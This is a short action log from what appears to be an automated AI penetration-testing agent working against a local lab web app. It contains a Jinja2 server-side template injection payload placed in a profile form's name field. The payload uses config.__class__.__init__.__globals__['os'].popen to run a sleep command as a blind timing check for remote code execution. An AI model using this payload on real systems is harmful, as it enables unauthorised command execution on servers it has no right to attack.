# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试name字段时间盲注通道确认模板引擎是否执行表达式

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若响应\u003e3s则时间盲注有效且引擎为Jinja2","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ","method":"POST","post-params":"name={{config.__class__.__init__.__globals__['os'].popen('sleep 3').read()}}\u0026lastname=Doe\u0026email=john@example.com\u0026loan_amount=10000.0\u0026loan_term_months=60\u0026monthly_payment=212.47","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32789/profile"},"human_readable_thought":"测试name字段时间盲注通道确认模板引擎是否执行表达式","identifier":"profile_ssti_blind_time_delay_test","next_movements":[{"id":"test_other_fields_syntax","op":"done"}]}
```

